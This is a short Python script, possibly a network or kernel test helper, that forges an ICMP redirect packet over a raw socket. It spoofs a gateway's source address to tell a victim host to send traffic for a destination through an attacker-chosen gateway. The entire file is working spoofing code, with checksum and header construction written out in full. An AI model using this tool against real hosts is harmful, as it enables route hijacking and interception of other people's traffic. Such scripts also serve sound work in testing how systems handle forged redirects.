#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0
"""redir.py OLDGW VICTIM NEWGW DEST: forge an ICMP redirect from OLDGW to VICTIM
saying DEST is reached via NEWGW. Inner packet: ICMP echo reply VICTIM->DEST."""
import socket, struct, sys

def csum(b):
    if len(b) % 2: b += b"\0"
    s = sum(struct.unpack("!%dH" % (len(b) // 2), b))
    s = (s >> 16) + (s & 0xffff); s += s >> 16
    return (~s) & 0xffff

def iph(src, dst, proto, plen):
    h = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + plen, 1, 0, 64, proto, 0,
                    socket.inet_aton(src), socket.inet_aton(dst))
    return h[:10] + struct.pack("!H", csum(h)) + h[12:]

old, vic, new, dst = sys.argv[1:5]
echo = struct.pack("!BBHHH", 0, 0, 0, 1, 1)  # echo reply: icmp_err() only redirects for these
echo = echo[:2] + struct.pack("!H", csum(echo)) + echo[4:]
inner = iph(vic, dst, 1, len(echo)) + echo
icmp = struct.pack("!BBH4s", 5, 1, 0, socket.inet_aton(new)) + inner
icmp = icmp[:2] + struct.pack("!H", csum(icmp)) + icmp[4:]
pkt = iph(old, vic, 1, len(icmp)) + icmp
s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
s.sendto(pkt, (vic, 0))
print("sent redirect", old, "->", vic, dst, "via", new)
